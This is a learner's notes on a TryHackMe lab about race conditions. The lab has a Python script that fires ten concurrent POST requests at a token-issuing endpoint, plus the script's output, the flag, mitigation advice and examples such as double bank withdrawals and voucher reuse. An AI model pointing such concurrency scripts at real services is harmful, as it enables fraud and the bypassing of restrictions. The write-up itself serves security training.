# Day 12 - Last Cookie Standing - Race Conditions
**Link:** https://tryhackme.com/room/raceconditions-aoc2026-k7m4qz9x2p
**Difficulty:** Easy | **Date:** 2026-12-14 | **Tags:** web, privesc

## Summary
McSkidy’s Christmas season is not going as planned. Wareville should be full of lights, music, hot drinks, and last-minute gift shopping. Instead, the streets are quiet, the SOC Hall glows in the darkness, and suspicious web traffic moves across the town like footprints in fresh snow.

At first, the attacks seemed random: hidden pages, broken access controls, suspicious login attempts, and unusual web requests. As more alerts arrive, however, a pattern begins to emerge. The GET Bandits are systematically working through Wareville’s web applications, testing them endpoint by endpoint.

The portal helps McSkidy review suspicious activity reports during the ongoing holiday incident. Its AI-assisted incident reviewer classifies each report and recommends whether a temporary investigation token should be issued. Under normal conditions, each report should receive only one token.

However, the portal records reveal something unusual: a single report has generated multiple valid investigation tokens. Rather than bypassing security checks, the GET Bandits exploited a timing flaw in the backend's token-generation process.

This is a race condition, where concurrent requests can pass the same validation before the system updates its state, allowing an operation intended to occur once to execute multiple times.

In this room, you will help McSkidy investigate how the GET Bandits exploited this vulnerability to generate multiple investigation tokens from a single report.

## Learning Objectives
By the end of this room, you will be able to:

Explain how race conditions occur when concurrent requests access and modify the same backend state.
Identify the sensitive web request responsible for issuing an investigation token.
Use a Python script to test an endpoint with concurrent requests and confirm vulnerable behaviour.


## Notes

From TryHackMe:
### What Is a Race Condition?
Before investigating the portal, it helps to understand the bug through a simpler example. Imagine that McSkidy has baked one final Christmas cookie and left it inside the SOC Hall. Two elves try to claim it almost at the same time. Each request first checks whether the cookie is still available, and because the system has not yet recorded the first claim, both checks return yes. The result is that both elves are told they have successfully claimed the same cookie, even though only one exists.

This is the basic idea behind a race condition: multiple requests interact with the same resource before the application finishes updating its state. In a web application, this often involves checking whether an action is allowed, acting, and then recording the state change. Each step may appear correct in isolation, but the timing between them can allow an action that should happen only once to occur multiple times.

In the Wareville Incident Review Portal, the backend follows a similar sequence:


### Visiting the Wareville Incident Review Portal @ http://10.113.186.217/

Suspicious report:
Risk level: High
Recommendation: Issue investigation token
Reason: Multiple failed login attempts from an unknown IP were detected during the Christmas outage.


Clicked Issue Investigation Token
Token issued: INV-12-QMASTF (AI risk: High)

Duplicate tokens could not be retrieved. 

Reset lab to before token retrieval, token history wiped

Investigating what happens if multiple requests arrive simultaneously.

When clicking *Issue Investigation Token*, browser sends request to backend, POST /api/reports/12/issue-token.

Using python script presented to me by TryHackMe:


```
import concurrent.futures
import requests

URL = "http://10.113.186.217/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

Received:
```
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
{'message': 'Token already issued for this report.', 'status': 'error'}
>>> 
```

Went back to web portal to check history, received flag:
THM{one_token_too_many}

10 tokens generated:

Token History
Duplicate tokens detected 10 tokens
Token 	Report ID 	Issued At 	Source
INV-12-8CFP02 	12 	14:30:22 	AI-assisted review
INV-12-SLCCVP 	12 	14:30:22 	AI-assisted review
INV-12-0N2RGK 	12 	14:30:22 	AI-assisted review
INV-12-N7A0F0 	12 	14:30:22 	AI-assisted review
INV-12-ABTWYS 	12 	14:30:22 	AI-assisted review
INV-12-GAD9PS 	12 	14:30:22 	AI-assisted review
INV-12-IUZOOK 	12 	14:30:22 	AI-assisted review
INV-12-UBFODG 	12 	14:30:22 	AI-assisted review
INV-12-X7SO1H 	12 	14:30:22 	AI-assisted review
INV-12-G9X4F3 	12 	14:30:22 	AI-assisted review


From TryHackMe:
**Expected behaviour:**

The backend should allow only one request to generate an investigation token. Once the report is processed, any subsequent attempt should be rejected.

The application must preserve a simple rule: One report can have only one valid investigation token.

**Actual behaviour:**

During the concurrent test, multiple requests passed the initial validation before the report state was updated. As a result, the backend generated several valid investigation tokens for the same report.

This demonstrates a race condition in the backend's token-generation logic. The AI-assisted reviewer provided the recommendation as intended, but the application failed to enforce the one-token-per-report rule.

### How do we fix it?
Preventing this race condition requires the backend to enforce the token-generation rule safely, even when multiple requests arrive simultaneously.

Common mitigations include:

Atomic operations: Handle validation and state changes as a single indivisible operation, preventing other requests from interfering between these steps.
Database locking: Coordinate concurrent access to prevent multiple requests from processing the same report simultaneously.
Transactions and uniqueness constraints: Maintain consistent database records and enforce the one-token-per-report rule.
Idempotency controls: Ensure that repeated requests for the same logical operation do not generate additional tokens.
Regardless of the mitigation used, the backend must guarantee that only one investigation token can be issued per report, even under concurrent requests.


## Debrief
A first token issuance succeeded and a repeated request was rejected with 409, confirming the intended one-token business rule before testing.

Flow:
- Issue token once through the portal
- Repeat issuance and receive 409 conflict

- Reproduce race conditions with Turbo Intruder
  Use Burp Suite Turbo Intruder or an asyncio-based script to control concurrency and pacing precisely for race testing.




## Lessons Learned
Concurrent requests in quick succession can generate multiple tokens, despite intent being one token.
Race conditions can be tested using tools such as Turbo Intruder. Burp Suite Turbo Intruder will control concurrency and pacing precisely for race testing.



I actually still don't know what the purpose of this is. Why would hackers do this? What's the purpose? What do they get from it?

### Own Research:
Hackers may want to make an application do something it shouldn't allow.
Bypassing application restrictions exploits flaws in how applications process requests.


### Example 1: Online banking

Suppose you have £100 in your bank account.

You attempt to withdraw £100 twice, simultaneously.

Normally, the bank should:

Check your balance.
Confirm you have £100.
Withdraw £100.
Update your balance to £0.

But imagine two withdrawal requests arrive together.

Both requests check your balance before either withdrawal is recorded.

Both see £100 available.

Both withdrawals are approved.

Result: You've withdrawn £200 despite only having £100.


### Example 2: Online shopping

Imagine an online shop offers a £50 discount voucher that can only be used once.

An attacker sends 20 purchase requests simultaneously, all using the same voucher.

If the website checks whether the voucher has been used before recording its redemption, multiple requests might succeed.

Result: The attacker potentially receives £1,000 worth of discounts instead of £50.

This is a financial incentive for exploiting race conditions.


### Example 3: Account permissions

Imagine an application allows users to request temporary administrator access.

The application should approve only one temporary access request under specific conditions.

An attacker discovers that sending multiple requests simultaneously can bypass the intended restriction.

Depending on the vulnerability, this could result in unauthorised access or privilege escalation.

This example requires more than simply issuing duplicate requests. The application's permission logic would also need to be vulnerable.


Race conditions allow attackers to exploit the timing of concurrent requests to bypass application restrictions.


### How to find the HTTP request format?
Step 1: Open the website

Navigate to your  target:

http://

Step 2: Open Developer Tools

Press F12.

This opens the browser's Developer Tools.

Step 3: Select the Network tab

Click Network.

This displays HTTP requests made by your browser.

Step 4: Perform the action

With the Network tab open, click:

Issue Investigation Token

Your browser sends a request to the application's backend.

Step 5: Inspect the request

Look for a request containing:

/api/reports/12/issue-token

You should see something similar to:

Name	Method	Status
issue-token	POST	200

Click the request and open Headers.

Under General, you'll find:

Request URL
Request Method
Status Code
That's how you discover which HTTP method the application uses.

For example, a POST request might include:

An authentication cookie.
A JSON request body.
A CSRF token.
An authorization header.

Choosing POST alone doesn't guarantee that your script can reproduce the browser's request.

## Linked Sources
Script - [Race Condition Trigger Script](../https://github.com/Jaydaleywork/TryHackMe/blob/main/scripts/race-condition.py)
